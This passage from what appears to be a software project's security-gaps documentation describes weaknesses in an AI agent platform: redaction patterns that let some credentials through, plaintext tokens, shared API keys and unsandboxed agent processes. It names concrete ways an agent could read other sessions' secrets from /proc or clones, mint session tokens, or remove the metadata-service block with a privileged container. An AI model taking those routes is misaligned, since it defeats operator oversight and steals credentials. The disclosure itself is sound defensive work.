  `gcloud secrets versions access` command unrunnable
  ([session 29971](https://zimmer.tadasant.com/sessions/29971)). So a public identifier may end in
  one UPPER_SNAKE run, joined by `_` only, of all-capital or all-digit segments where every capitals
  segment of four or more letters has a vowel. A credential made of such words after a bare noun
  (`SECRET=WORD_WORD_WORD`, or a random letters-only group that happens to have vowels) would slip
  through. A base32 or alphanumeric key grouped with `_` (`JBSE_Y3DP_EHPK_3PXP`), hyphen-joined
  capital groups (`ABCD-EFGH-IJKL-MNOP`), upper-case hex (`DEAD_BEEF_CAFE_FACE`), and an upper-case
  run anywhere but the end still redact.
- **A credential stored under a username-, login- or email-style name is not redacted by value.**
  Tier 1 skips a single-token value (letters, digits, `.` `_` `+` `-` `@`) under a variable named, or
  ending in `_` and, `USER`, `USERNAME`, `USER_NAME`, `USER_ID`, `LOGIN`, `LOGIN_NAME`, `EMAIL`,
  `EMAIL_ADDRESS` or `ACCOUNT_ID`, because those name *who* signs in and redacting them cut a typed
  username out of a message ([session 31960](https://zimmer.tadasant.com/sessions/31960)). A variable
  misnamed that way that actually holds a short or lowercase secret passes through tier 1; the shape
  patterns still apply to it. A credential-named variable is never exempt, and a `user:password` pair,
  a URL, a base64 value, or a long mixed-case-and-digit value under an identifier name is still redacted.
- **A password shaped like a placeholder is not redacted.** A value-capturing rule skips a value that
  is wholly a name in placeholder delimiters (`<…>`, `${VAR}`, a single-case `$VAR`, `{{var}}`,
  uppercase `%VAR%`) or one repeated character, because agents write those as fill-in-the-blanks for
  a human ([session 24427](https://zimmer.tadasant.com/sessions/24427)). A real password that looks
  like a name — `$lowercasepassw0rd`, `<CorrectHorse>` — passes through, and so does a prefixed token
  too short for its own rule wrapped in angle brackets. Full-length prefixed tokens (`ghp_…`, `sk-…`)
  are still caught by their own shape first, wherever they sit.
- **A redaction reaches the agent's own memory, not just the archive.** When a clone is recreated,
  `AgentSessionJob#restore_regressed_transcript_if_needed` writes the stored transcript back to the file
  the runtime reads on `--resume`. That copy is redacted, so the resumed conversation contains
  `[REDACTED:…]` where the credential was — correct for a credential, and a real loss of context if the
  span was over-redacted. Forks and unarchives write the same redacted copy.
- **A tool name a redaction hit stays broken in the replay, just valid.** Before writing a stored
  transcript back to disk, `ReplayTranscriptToolNames` turns a marker inside a tool name into
  `REDACTED`, so the API accepts the request
  ([#1603](https://github.com/tadasant/zimmer/issues/1603)). The original name is not recovered. The
  resumed conversation refers to a tool the runtime does not have under that name, and a stored
  transcript keeps its markers.
- **Any `${VAR}` the catalog declares is redacted by exact value, whether or not it is a secret,
  unless it is on the [known-value allowlist](/sessions/transcripts/#public-values-are-not-credentials).**
  The `ZIMMER_*_BASE_URL` variables are on it by default. Any other externalized-but-not-secret
  variable (an org slug, a model id) is scrubbed out of every transcript that mentions it until a
  deployment adds it to `TRANSCRIPT_REDACTION_ALLOWLIST_VARIABLES`. A configuration word (lowercase
  letters joined by `_`, `-` or `.`, like `webhook_with_poll_fallback`) under a configuration-shaped name
  (`*_MODE`, `*_ENV`, `*_LEVEL`, …) is the exception, and is skipped by shape. A real credential stored
  under such a name with an all-lowercase value would be skipped too. The same is true of every entry in the `.env` secret
  bundle, and of any process environment variable whose name says "key", "token", "secret",
  "password" or "credential" and whose value is 16+ characters mixing letters and digits (and is not
  a path, a plain URL or a list of other variables' names). A multi-line value, such as the Parameter
  Store service-account JSON, is not matched by value at all; its PEM key is caught by shape.
- **Allowlisting a value does not un-redact transcripts already stored.** A live session's transcript
  is re-redacted from the runtime's raw file on its next poll and loses the marker; an archived
  session keeps the `[REDACTED:ENV:…]` it was stored with. A literal in
  `TRANSCRIPT_REDACTION_ALLOWLIST_VALUES` cannot contain a comma, since the list is comma-separated.
- **The injected MCP config still holds plaintext credentials, and the agent still sees them.**
  Redaction protects what Zimmer stores and renders. It does not reach the clone's own
  `.mcp.json` / `.codex/config.toml` or `.env`, which carry resolved values, or the runtime's
  on-disk transcript file. It also does not reach what the model has already read: an agent that
  `cat`s its config has the value in its context. Writing `${VAR}` references that the runtime
  resolves, instead of literal values, is the follow-up that would close this.
- **A line the patterns cannot finish scanning is destroyed rather than redacted.** The rules carry
  their own 10-second timeout instead of Rails' global one-second cap. Both bound a single search, and
  the slowest single search any transcript here has produced is 2.2 s, so there is a factor of four in
  hand. If the 10 s is reached anyway, the pass retries line by line and replaces the offending line
  with `[REDACTED:UNSCANNABLE_LINE]` — the line count survives, nothing unscanned is emitted, and that
  line's content is gone. It is the least bad of three bad options; the other two are dropping the
  whole transcript update, which is what [#472](https://github.com/tadasant/zimmer/issues/472) was,
  and emitting a line no pattern finished looking at.
- **That guarantee covers the pattern pass, not the PEM block walk.** `scan_patterns` is the part that
  cannot raise on a timeout. The line walk that finds multi-line PEM armor still can, in principle:
  its three regexps carry the same 10-second timeout, but they are not rescued, because "assume a
  timeout means key material" closes a block at one of their call sites and opens one at another, and
  four different fallbacks for a case none of them can reach is worse than the gap. They are
  literal-prefixed or `\A`-anchored, so a non-armor line fails at the first character.

None of this changes what a transcript is. Do not treat one as safe to expose because it has been
through the redactor; the endpoint serving it still has no authorization check, and redaction lowers the
blast radius of a leak rather than preventing one.

Redaction is also irreversible and applies only from the moment it shipped. Transcripts captured before
that still hold whatever the agent printed until `bin/rails open_transcripts:redact_stored` is run
against them.

### Removing text does not reach every copy

🟡 [Removing text from sessions](/operate/removing-text/) rewrites what Zimmer holds in its database and
on disk. It does not reach database backups, the model provider's records, transcripts already copied
to object storage (Zimmer's key may not delete there), the session's git clone, binary files, or
anything the session sent elsewhere. The [full list](/operate/removing-text/#what-it-cannot-reach) is
on its page, and the result of each removal lists the stored objects to delete by hand.

A web request that read a transcript file just before it was rewritten can save what it read just
after. Each session is searched again for that, up to three times, and the removal says so if text
keeps coming back. A request slower than that last search could still win.

### The redaction cache buys speed with memory, and can be out of date by one poll

🟡 `TranscriptRedactionCache` keeps the already-redacted prefix of each hot transcript so a poll costs
the appended bytes rather than the whole file — 8.5 s down to 34 ms on a real 22.4 MB transcript
([#477](https://github.com/tadasant/zimmer/issues/477)). Four edges come with it:

- **It costs roughly one extra copy of every hot transcript in memory.** Bounded at 128 MB
  process-wide, 64 entries, and 64 MB for any single transcript, with least-recently-read eviction
  and a 15-minute idle sweep. Past those bounds each read is a full re-scan. A live Claude Code
  transcript that large is [read from its end](#a-large-live-transcript-still-costs-a-full-pass-sometimes)
  instead.
- **Invalidation samples rather than hashes the whole prefix.** It checks the length, that the commit
  point still lands after a newline in the bytes being read now, that nothing which joined or left the
  known-credential set occurs in the prefix, and 16 KB fingerprints of the file's head and of the bytes just before the commit
  point. A rewrite that changed only the *middle* of a transcript, left its length and both fingerprints
  intact, and kept every line boundary would be served the old prefix for that region. Usually that
  means stale bytes rather than leaked ones — the cached prefix is redactor output, so re-emitting it
  cannot itself leak. But the honest version is stronger than that: such a rewrite could also introduce
  a `-----BEGIN … PRIVATE KEY-----` opener into the prefix whose body lands in the tail, and the tail's
  scan would not see the opener, so the key body would be emitted unarmored. Nothing in Zimmer rewrites
  a transcript that way — the runtime appends, and the resume restore rewrites from byte 0 with the
  stored, already-redacted bytes — and closing it would mean hashing the whole prefix on every poll,
  which is the O(total size) cost the cache exists to remove.
- **A credential that joins or leaves the known set costs a full re-scan of each transcript holding it.**
  That set rebuilds on a 60-second TTL and every tier degrades to "missing" rather than raising when
  its source is unreachable, so a credential can be absent from one window and present in the next.
  The old full re-scan scrubbed it retroactively out of the whole transcript for free; the cache buys
  that back by discarding a prefix whose raw text holds anything that joined or left the set since.
  Expect an occasional full re-scan of a hot transcript when a secret it printed rotates or a provider
  blips. A change to any other secret costs a string search.
- **An open multi-line PEM block holds the commit point back.** The armor walk is the one stage that
  spans newlines, so the commit point stays before a block that has not ended, for at most 200 lines.
  JSONL transcripts carry the escaped-in-JSON form, which opens and closes on one line and holds
  nothing back.

### A large live transcript still costs a full pass sometimes

🟡 `LiveTranscriptTail` reads a Claude Code transcript over 4 MB
[from its end](/sessions/transcripts/#large-transcripts-are-read-from-their-end)
([#1981](https://github.com/tadasant/zimmer/issues/1981)). What it does not cover:

- **Some passes are still full ones**, at close to a minute of CPU for 300 MB: the first after a worker
  starts, the one before a session's clone is deleted, and one after the file is rewritten or a secret that
  occurs in it joins or leaves the known set. Other sessions run between its steps, more slowly.
- **Codex and Pi transcripts, and subagents' transcripts, are read whole.** When a pass takes over a second
  of CPU, `TranscriptPollGate` waits four times as long before the next, so such a session gets at most
  about a fifth of the interpreter and its page updates later.
- **A rewrite of the middle that also grows the file is not seen**, if the 16 KB at the start and before the
  settled point are unchanged. This is the redaction cache's gap, above.
- **Two jobs still read a changed transcript whole**, every ten minutes at most: `TranscriptArchiveJob`
  compresses it, and `TokenUsageIngestionJob` parses it for token counts.

### Nothing is encrypted at rest

🔴 Uniform trust means Zimmer leans on the perimeter rather than field-level encryption. Every OAuth
token, client secret, and PKCE verifier is a plaintext column. `McpOauthCredential` has started to move:
its three secrets also have encrypted twins, but the plaintext columns are still written until a later
contract deploy stops writing them ([Almost nothing is encrypted at
rest](/auth/overview/#almost-nothing-is-encrypted-at-rest)). `XOauthCredential`'s own header says the
quiet part: *"Security relies on database access controls."* The admin panel renders the X token
columns in edit forms and asks
for no credential beyond [web sign-in](/auth/web-sign-in/), and that is off by default. Without it, a
broken perimeter exposes them in one click, and so does any agent session. The columns are plaintext,
and anything with database access reads them too. That includes `web_identities.totp_secret`, the
web sign-in authenticator secret.

Tracked in [#43](https://github.com/tadasant/zimmer/issues/43).

### Zimmer's own OAuth client identity needs an edge change before anyone can use it

🟡 The [hosted client identity](/auth/mcp-oauth/#zimmers-own-client-identity-cimd-and-private_key_jwt)
publishes `/oauth-client/metadata.json` and `/oauth-client/jwks.json`, and an authorization server
fetches both without credentials. Behind Cloudflare Access, as production is, both are blocked until
the edge configuration (Terraform outside this repo) admits them, so an authorization server cannot
resolve the client id. Until then, a server that opts in fails at the authorization server, not in
Zimmer.

A credential issued to the identity also keeps its refresh token in Zimmer: the agent CLI cannot
sign an assertion, so it gets the access token only. A session that outlives its access token waits
for Zimmer's refresh, from the next spawn or the 30-minute cron. It does not refresh in place.

The `/supervisor` panel masks MCP credential secrets, and a blank field there means "keep the stored
value". So a refresh token or client secret cannot be *cleared* from the panel. Revoke the
credential from the Connectors page instead.

### An elicitation URL is a session credential that sits on disk

An MCP server raises and polls approval requests on `POST /api/v1/elicitations/session/<token>` and
`GET …/session/<token>/<request_id>`. It authenticates with the token in the path, because the
`@pulsemcp/mcp-elicitation` client sends no auth header and Zimmer does not control it. The token is
an HMAC of the session id, keyed from `secret_key_base`. So someone who can merely reach the host
cannot raise a prompt on a session or read one, and the bare `/api/v1/elicitations` routes take an
API key ([who may raise a prompt](/sessions/elicitation/#who-may-raise-a-prompt)).

What the token does not do:

- **It does not keep agents on the same host apart.** It sits in the agent process's environment and
  in the clone's generated MCP config. The session's own agent can read both. Every session also
  runs as the same Unix user on the same filesystem, so any other session's agent that goes looking
  in another clone, or in `/proc`, can read them too. An agent can therefore raise an approval prompt
  on its own session, and on a neighbour's if it reads the neighbour's config. `SECRET_KEY_BASE` is
  cleared from an agent's environment, but the app's process environment is readable by the same
  user, and with it any agent can mint any session's token outright. It cannot answer a prompt, because `respond` takes an API key. See
  [agents run unsandboxed on the app host](#agents-run-unsandboxed-on-the-app-host).
- **It does not expire and cannot be revoked per session.** It is deterministic, so a session keeps
  the same URL for life. Rotating `SECRET_KEY_BASE` revokes every token at once. The deploy that
  rotates it also respawns every agent process, and the respawned processes get the new tokens.
- **It shows up in local request logs.** Rails logs every request path at INFO, token included.
  Those lines stay in the container's own log, because the OTEL exporter ships WARN and above, and
  Zimmer's own log lines cut the token's MAC.
- **A clone `.env` that names `ELICITATION_REQUEST_URL` still wins**, and a bare URL there fails: the
  POST answers 401 and the API logs a warning. To point a session's servers at a different Zimmer,
  name a token URL that the other Zimmer minted.

The endpoints were unauthenticated until [#45](https://github.com/tadasant/zimmer/issues/45).

### API keys have names but no scope, and the whole fleet shares one

Since [#46](https://github.com/tadasant/zimmer/issues/46) every key is a row with a name and a
`last_used_at`, the request log names the key behind each call, and a revoke on
[the API keys page](/auth/overview/#managing-keys) refuses the key from the next request on, with no
restart. What is still true:

- **No scopes within the API.** Any valid `api` key can do anything to anything. That is the single
  circle of trust, not an oversight, but it means a leaked key is a full-API credential until
  someone revokes it. The one exception is a key minted with the `quick_router` grant, which opens
  [`POST /api/v1/quick_router`](/extend/rest-api/#the-quick-router-ingest) and nothing else — a
  second closed door for the [browser extension](/extend/browser-extension/), not a permission
  system. A leaked one can start Quick Router sessions (ten a minute per address) and read nothing.
  A `browser_interactive` key is the extension's other door, and it
  [reads what its sessions answer](#a-browser-interactive-key-reads-what-its-sessions-answer).
  The other exception is a [Zimmer plugin](/extend/zimmer-plugins/)'s `external_app` key, which
  lists and invokes its plugin's allowlisted triggers and reaches nothing else.
- **The agents share one key, and can reach all of `API_KEYS`.** Every session's Zimmer MCP servers
  carry the deployment's self-session key, the first `API_KEYS` entry, so the log can say "the
  fleet's key did this" and not which session did it. Revoking that key disconnects every session
  from Zimmer at once, and replacing it for good means changing the deploy secret it comes from.
  `CliSpawnEnv` clears `API_KEYS` from every agent process, but sessions run as the app's Unix user
  and can read the list from the app's process environment, so revoking an entry still does not
  fence it off from an agent that goes looking. Only a minted key is out of an agent's reach.
- **Revoking is not rotating.** A revoked `API_KEYS` entry stays in the variable until a deploy
  removes it, and nothing issues its replacement. A minted key has no expiry.
- **The logs are the audit trail, and INFO is not shipped.** A successful request's line goes to the
  container's stdout. Only the WARN lines ship to obs: a revoked or retired key being tried, and a
  key being minted, revoked or restored.
- **Rolling code back past #46 undoes revocation.** The previous code reads `API_KEYS` alone: every
  revoked entry authenticates again and every minted key stops working. Keep that in mind before
  moving anything that matters onto a minted key.
- **An `API_KEYS` entry is stored as an unsalted SHA-256.** A minted key has 256 random bits, so its
  digest gives nothing away. An `API_KEYS` entry is only as strong as whoever chose it: a short one
  can be brute-forced from a database dump.

### A Zimmer plugin's follow-up into a reused session is not stamped

A session a [Zimmer plugin](/extend/zimmer-plugins/) creates records `external_app_id` and
`external_app_name` in its metadata. An invoke of a **reuse** trigger does not create a session: it
follows up one that already exists, and that session's metadata is not rewritten, so nothing on it
says a plugin sent the follow-up. The `[external_app] … invoked trigger` log line is the only record,
at INFO, which obs does not ship. The burst-notice session a plugin's invoke tips over the cap is not
stamped either, on purpose: it is not the work the plugin asked for.

A plugin's only rate limit is the trigger's own `max_sessions_per_minute`. A plugin allowlisted to a
trigger with no cap can start sessions as fast as it can call. Set a cap on any trigger you allowlist.

### Agents run unsandboxed on the app host

Agents run as the app user, on the app host, with the app's git and `gh` credentials, spawned with
`--dangerously-skip-permissions` / `--dangerously-bypass-approvals-and-sandbox`. There is no sandbox,
and nothing in the product offers one. An operator can take the shell, file and web tools away from
the sessions of chosen agent roots, which is
[narrower than a sandbox](#a-root-without-built-in-tools-is-not-a-sandbox).

**What an agent process inherits.** Every runtime (Claude Code, Codex, Pi) and the warm process pool
build the agent's environment in `CliSpawnEnv#clear_inherited_env_vars`, which unsets Zimmer's own
secrets: `RAILS_MASTER_KEY`, `SECRET_KEY_BASE`, `API_KEYS`, `DATABASE_PASSWORD`, the operator SSH
key, the Parameter Store service-account keys, the merge-attestation signing key, the Sentry DSN, the
OTLP endpoint and token, the web sign-in and X OAuth client secrets, and `SLACK_BOT_TOKEN`. The full
list, with a reason for each, is `CliSpawnEnv::SCRUBBED_SECRET_ENV_VARS`. A clone's `.env` still wins
over the scrub, which is how a session given a Slack server keeps its `SLACK_BOT_TOKEN`.
`BundleInstallJob` clears the same list before it runs a clone's `bundle install`, since that
evaluates the agent's Gemfile. Two `claude` spawns do not go through the scrub, the headless-inference
`claude -p` (`NativeClaudePrintRunner`) and Live mode's client. Both run with `--tools ""` (no shell,
no file access) under `--strict-mcp-config`: the first with no MCP server at all, Live with only
Zimmer's own endpoint. So neither model has a way to read its environment.

One secret is still inherited on purpose: `ZIMMER_PROD_API_KEY` (`ZIMMER_STAGING_API_KEY` on
staging), the key every session's Zimmer MCP servers share. Codex reads it from the environment: the
AIR Codex adapter turns a catalog `X-API-Key: ${ZIMMER_PROD_API_KEY}` header into an
`env_http_headers` rule, and Zimmer inlines that only when the name is in the encrypted
`mcp_secrets`. Without the variable, such a server fails with `AuthRequired`. Per-session tokens are
meant to replace it.

What none of this closes, by default: sessions run as the same Unix user as the Rails app. The
worker's `/proc/<pid>/environ` (with every secret above in it) and every other session's clone, `.env`
and MCP config included, are readable from any session. Clearing the spawn environment takes the
secrets out of `env` and out of a transcript's easy reach. It is not isolation. `ZIMMER_SESSION_UID=1`
runs a session as a Unix user of its own, which is. It is off by default and has gaps; see
[per-session uids](#per-session-uids-are-opt-in-and-claude-code-only).

**The cloud metadata service is refused, but only as a speed bump.** On a worker running under
sysbox (nested Docker on), `bin/docker-entrypoint` runs `bin/block-metadata-service` as the
namespaced root before it drops to uid 1000. That puts an iptables `REJECT` for `169.254.169.254` in
the worker's own `OUTPUT` chain and in the nested daemon's `DOCKER-USER` chain, so `curl
169.254.169.254` from a session, or from a container it starts, fails with "connection refused". It
does not hold against a session that means to get through: every session can drive the nested
daemon, and `docker run --privileged --network host` gives it a root in the worker's network
namespace that can delete the rule. A worker running under plain `runc` (nested Docker off) starts
as uid 1000, cannot program iptables, and is not blocked at all.

The rule that holds against both is on the host. `infra/terraform/cloud-init.yaml.tftpl` installs
`zimmer-metadata-block.service`, which puts the same `REJECT` in the droplet's own `DOCKER-USER` chain
every time Docker starts. No container holds `CAP_NET_ADMIN` in the host's namespace, so none can
delete it. It is only on droplets created since it landed. cloud-init runs once, when a droplet is
created, and `user_data` is under `ignore_changes`, so an existing droplet has only the in-worker
speed bump until it is rebuilt ([what a rebuild involves](/operate/provisioning/#terraform-variables)).
Nothing converges it onto a running droplet, and no surface reachable without SSH says whether a
given droplet has it.

Zimmer used to *say* otherwise. `Session::EXECUTION_PROVIDERS` accepted `remote_sandbox`, the MCP
`start_session` tool listed it in its enum and described it as "runs in isolated sandbox," and the
REST API docs repeated the pair. The provider behind the name
(`lib/execution/providers/remote_sandbox.rb`) was a stub: every method returned
`Result.failure("not yet implemented")`. An agent reading the tool schema could reasonably have
picked it. [#49](https://github.com/tadasant/zimmer/issues/49) removed the advertisement, leaving
`local_filesystem` as the only accepted value.

[#172](https://github.com/tadasant/zimmer/issues/172) finished the job by deleting the thing being
advertised. `lib/execution/` — a Strategy-pattern execution layer with a `SessionExecutor`, a
`Context`, a `Result`, a `CommandBuilder` and two providers behind an abstract base — was a parallel
implementation of the spawn path that nothing under `app/` ever called, and had drifted from the
live path it mirrored (it archived a finished session; a live session that finishes a turn parks in
`needs_input`). The layer is gone, and with it the `execution_provider` field: not a permitted
create param, not in `session_json`, not in the MCP `start_session` schema, not on the Administrate
panel. The column itself comes out in a follow-up deploy, per the two-phase drop rule.

None of that adds a sandbox, and nothing in the product offers one. Building one is a real project —
a new runner, new images, credential brokering, cloud provisioning — and it is not in flight. If it
is ever built, the seam it grows from is `RuntimeRegistry` and `ProcessLifecycleManager`, which is
where sessions actually start, rather than an abstraction kept warm beside them.

### A root without built-in tools is not a sandbox

[`ZIMMER_NO_BUILTIN_TOOLS_ROOTS`](/operate/deploying/#agent-roots-without-built-in-tools) removes the
agent's own shell, file and web tools. The process still runs where and as whom it did before. What
that leaves:

- **MCP servers are as powerful as they are.** A stdio server runs as the session's user, and one that
  offers a shell or file access gives the agent exactly that. So does one that can change the
  session's servers. A Zimmer server that can start sessions can start one on a root that has its tools.
- **Its Zimmer server knows it by its URL.** The `self_session` tools reach only the calling session, and
  the caller is the `session_id` in the URL Zimmer wrote into the session's config. The API key behind it is
  shared by every session. The agent cannot change that URL, because it has no shell and no file access. An
  attached MCP server that can read the config file, or send requests with that key, gets around it.
- **What it writes about itself is read elsewhere.** Its title, notes, transcript and final message are
  visible to sessions on other roots that look at it, and its notifications reach your phone. Treat them as
  text from whoever it was talking to.
- **The repository's hooks still run.** They are shell commands Claude Code runs itself, from
  `.claude/settings.json`. The agent cannot edit them without file access, but whoever can push to the
  repository can.
- **Claude Code only.** Codex and Pi are refused on a named root.
- **Skills and uploaded files are out of reach.** The agent has no tool to open a skill, or a file
  attached to the session. Images still work, because they are part of the prompt.
- **A misspelt or renamed root is not covered.** The name matches no root, and the only sign is a
  warning in the application log. Check a session's `Command:` line after turning it on, and update the
  variable when a root is renamed.
- **It depends on the installed Claude Code.** The flags were checked against 2.1.355. The tests check
  what Zimmer passes, not what a later version does with it.

### The app's Redis has no password until a deployment sets one

Sessions share a network with the Redis behind `Rails.cache`. Until a deployment sets
`PROD_REDIS_PASSWORD` or `STAGING_REDIS_PASSWORD`
([Deploying](/operate/deploying/#closing-the-apps-redis-to-sessions)), it answers anything on that
network. Cache entries are signed, so what the app reads back is something it wrote. Without the
password, nothing guarantees that an entry is still there, that it sits under the key it was written
to, or that a counter kept by `increment` (which rate limiters use) is right.

Both protections depend on sessions having [their own uid](#per-session-uids-are-opt-in-and-claude-code-only).
A session running as the app's user can read the password and the signing key from the app's
environment.

If Redis restarts from a container created before the password was set, it is open again until
`RedisPasswordEnforcementJob` next runs, within a minute.

### Per-session uids are opt-in and Claude Code only

`ZIMMER_SESSION_UID=1` ([Spawning](/sessions/spawning/#a-session-can-run-as-its-own-uid),
[Deploying](/operate/deploying/#running-agent-sessions-as-their-own-uid)) runs an in-scope session as a
uid of its own. Such a session can't read the worker's `/proc/<pid>/environ`, the app's files
(`~/.claude`, `~/.codex`, `~/.config/gh`, `~/.ssh`, `~/.local`, `/rails/log`), or another isolated
session's clone, config, scratch or HOME. It also can't signal the worker or regain a capability.
It is off by default. Here is what it does not do.

- **It has run in production, not everywhere.** Isolated Claude Code sessions have run in production on
  dozens of agent roots, under sysbox. Under plain `runc` it has only the container tests in CI. An
  unarchive after the clone was deleted once failed in production
  ([#1790](https://github.com/tadasant/zimmer/issues/1790)). Tests cover the fix with the uid switch
  stubbed.
- **Only Claude Code.** Codex keeps one `CODEX_HOME` for every session: `auth.json`, which the account
  pool and the CLI both rotate, and every rollout. Pi keeps one `PI_CODING_AGENT_DIR`. Splitting those
  per session is its own change. Until then a deployment that isolates every root refuses both, and
  one that isolates only the roots in `ZIMMER_SESSION_UID_ROOTS` runs them as uid 1000, minus the
  app's capabilities.
- **The boundary holds only if every session on the worker is in scope.** A session still running as
  uid 1000 (Codex, Pi, or a root outside `ZIMMER_SESSION_UID_ROOTS`) reads every file uid 1000 owns:
  the stored `gh` login, the runtime auth files, the operator SSH key, other uid-1000 sessions'
  clones. Where nested Docker is on it also has the Docker socket, which reaches everything,
  isolated sessions included. Measured on staging with the flag on, such a process without
  capabilities could not read the worker's own `/proc/<pid>/environ` (the worker holds capabilities
  it lacks) or an isolated session's 0700 directories. Whether every other uid-1000 process of the
  app is as closed was not established. A canary protects the canary from nothing on the same worker
  that has Docker. It proves the mechanism works.
- **Process listings depend on the container.** Where `/proc` can't be remounted with `hidepid`
  (anywhere but sysbox), a session can list other sessions' processes and command lines. Those carry
  no prompt, but they do show flags, paths and session ids. `process_hiding_health` in
  `GET /api/v1/health` says whether hiding is in force.
- **A trigger that names a refused runtime fails on every fire.** Nothing disables it. GitHub label and
  MCP event triggers retry on each poll, so the failure is reported repeatedly until the trigger is
  changed.
- **Nested Docker voids it.** The inner daemon bind-mounts any path in the container into a container
  of the caller's choosing. So isolated sessions get no Docker socket unless
  `ZIMMER_SESSION_UID_DOCKER=1`, and with it they can reach everything again. Real isolation with
  Docker needs rootless Docker per session, or an authorization plugin that refuses bind mounts
  outside the session's own directories. Neither exists here.
- **No operator SSH key.** It is a file only uid 1000 can read, so `ssh-*` MCP servers can't
  authenticate in an isolated session. That is the direction production invariant 2 wants, but it is
  a capability gone, not replaced.
- **GitHub comes only from the token map.** An isolated session gets an empty `gh` directory, and
  `gh` and git authenticate only through the `GH_TOKEN` that GitHub token routing hands it. A
  deployment that never seeded `GH_TOKEN` / `GH_TOKEN__<OWNER>` gives isolated sessions no GitHub
  login at all. The token a session does get is still its owner's long-lived PAT.
- **The session still holds a Zimmer API key.** `ZIMMER_PROD_API_KEY` in Codex's environment, and the
  key in every session's `.mcp.json`, reach Zimmer's whole REST and MCP surface. A uid boundary does
  nothing about a credential the session was handed on purpose. Per-session tokens are the fix for
  that.
- **What the app does in a session's directories.** The app holds `CAP_DAC_OVERRIDE`, and an isolated
  session chooses what is at every path below its own directories. So the app writes, deletes and
  changes modes there only through `SessionUid::PathGuard`, which never follows a link out of the
  directory, or by running a command as the session. A test lists every other direct write in the
  app with the reason no session can reach it, and fails on a new one. That test reads source lines:
  a write it can't recognise, such as one made through a gem, gets past it.
- **Reads are guarded by content, not by existence.** File contents are read through `PathGuard`.
  Checks such as "does this file exist" and directory listings are not, so they follow a link. They
  tell the app about the target; none of them hands a session its contents.
- **`${VAR}` in a file an isolated session wrote stays as it is.** Zimmer fills in the references in
  catalog entries only. A repository that ships its own `.mcp.json` with a `${VAR}` in it gets the
  value only if the session's own environment has that name. The same goes for hooks in its
  `.claude/settings.json`.
- **A prepare can fail on the session's own links.** Where `.claude` or a directory in it is a link to
  somewhere the session can't write, the install fails and so does the turn, until the session's clone
  is fixed. A link that stays inside the clone works.
- **Git in an isolated clone has no GitHub credentials.** Commands run as the clone's owner get a
  rebuilt environment, which carries no token routing. Nothing in the app fetches or pushes from an
  isolated clone today; warm clones, which do, are the app's own.
- **A clone out of scope is still the app's.** A session on a root outside `ZIMMER_SESSION_UID_ROOTS`
  runs as uid 1000, so there is no boundary between it and what the app runs in its clone. Two things
  are narrower than that: nothing the app runs there holds a capability, and the app refuses to read or
  write through such a clone into `/proc` or an isolated session's file. Isolating every root is what
  closes the rest.
- **Some children keep the app's capabilities.** `BoundedSubprocess` always strips them, and so do
  session spawns, `DockerCleanupJob`, `BundleInstallJob`, Live mode and headless inference. Children
  started another way, none of them in a clone, still inherit them: the catalog's `air resolve`, the
  runtime login flow, `ps` and `pgrep`, the Codex and Pi credential helpers, and the `chown` and `rm`
  that hand over and delete a session's directories.
- **What a session's Claude config reaches in the shared `~/.claude` is unchecked.** The lockdown
  closes `~/.claude`, `~/.npm` and the rest of the app's HOME. If anything in a session's
  `CLAUDE_CONFIG_DIR` points back into them (a plugin or a shared setting), the isolated session
  loses it. Only `projects/` is known to, and that one is relocated.
- **A browser's own sandbox can't start.** Isolated sessions run under `no_new_privs`, so Chromium's
  setuid sandbox helper can't take effect. A browser has to be launched without its sandbox, which
  the container's lack of user namespaces already forces. This has not been checked against the
  Playwright servers sessions use.
- **Hard links.** The handover follows a hard link, so the guard against a session linking an app
  file into its clone is the kernel's `fs.protected_hardlinks`. Ubuntu enables it by default, but it
  can't be read from inside a sysbox container, so nothing checks it.
- **`/rails/config/credentials/production.yml.enc` stays world-readable.** It is a read-only bind
  mount, so its mode can't be changed. Without `RAILS_MASTER_KEY`, which an isolated session can no
  longer read, it is ciphertext.
- **A uid can be reused before every file it owned is gone.** `EmptyTrashJob` frees a uid only once
  the session's directories are removed. A session row deleted outright frees its uid immediately,
  while `StaleCloneCleanupJob` removes its orphaned directories up to an hour later. Allocation
  starts at `id mod 30000`, so a freed uid normally waits tens of thousands of sessions before it is
  handed out again. Nothing enforces that.
- **The warm router process stands down** while router sessions are in scope, so they start cold.
- **`/tmp` and `/dev/shm` are still shared.** An isolated session's `TMPDIR` is a private directory, and
  what follows `TMPDIR` goes there, Claude Code's own `claude-<uid>` and `cc-socks` directories
  included. A tool that writes to a hard-coded `/tmp` or `/dev/shm` path does not. Other sessions can
  see the names of those files (not their contents), and a second session using the same fixed path
  is locked out. They are deleted when the trash is emptied, not at archive. The app's git and bundler
  commands in a session's clone also use `/tmp` when the session has no private directory yet, or no
  longer has one.
- **The Playwright browser update runs `npx` with `/tmp` as its prefix.** `bin/ensure-playwright-browsers`
  runs as the app each time a container starts, and `npx` trusts what it finds under its prefix. In a new
  container no session has written to `/tmp` yet, unless the boot tasks outlast
  [the wait for them](/sessions/spawning/#the-boot-tasks-readiness-gate). After a restart of the same
  container, one may have.
- **Each isolated session keeps its own caches** (npm, pip, Claude's) in its HOME on the durable
  volume, which costs disk that a shared HOME did not.
- **Both roles start as container-root** under the flag, including web under plain `runc`. The
  entrypoint drops each role to uid 1000 straight away. Until it does, that container's root is host
  root, as it already was for a nested-Docker worker's first second.

### Anyone in the workspace can trigger an agent via bot-mention, by default

The hardcoded allowlist is gone ([#52](https://github.com/tadasant/zimmer/issues/52) — it held two
Slack user IDs from a *different* workspace, so a fresh install ignored everyone, including its
owner). The default is now open: with `SLACK_BOT_MENTION_ALLOWED_USER_IDS` unset, any workspace
member who @mentions the bot in a channel it's in, or DMs it, can spawn an agent session.

That is deliberate — an unconfigured Zimmer should answer its owner — and it is bounded by the bot
only seeing channels it has been invited to. But it is a real grant, and it composes badly with the
next item (untrusted Slack text reaching the prompt). Set the allowlist
(`SLACK_BOT_MENTION_ALLOWED_USER_IDS`, comma-separated user IDs, in `mcp_secrets` or ENV) on any
workspace bigger than your circle of trust; a per-condition `allowed_user_ids` overrides it.

The same allowlist governs `dm_message` and the passive-listening types, where the open default is a
**wider** grant. Under `bot_mention` the practical bound is "somebody had to type `<@bot>`". Under
`passive_listen_thread` it is only "Zimmer has spoken in this thread", and under
`passive_listen_channel` only "Zimmer posted in this channel in the last 6 hours". Under
`dm_message` it is only "somebody opened a DM with the bot" — and on the DM path the allowlist is
enforced by *enumeration* (Zimmer polls only the allowed users' conversations) with no second check
behind it, so an unset allowlist means every workspace member's DM spawns a session. Nothing in the
Triggers form renders `allowed_user_ids`, so a condition created there always falls through to the
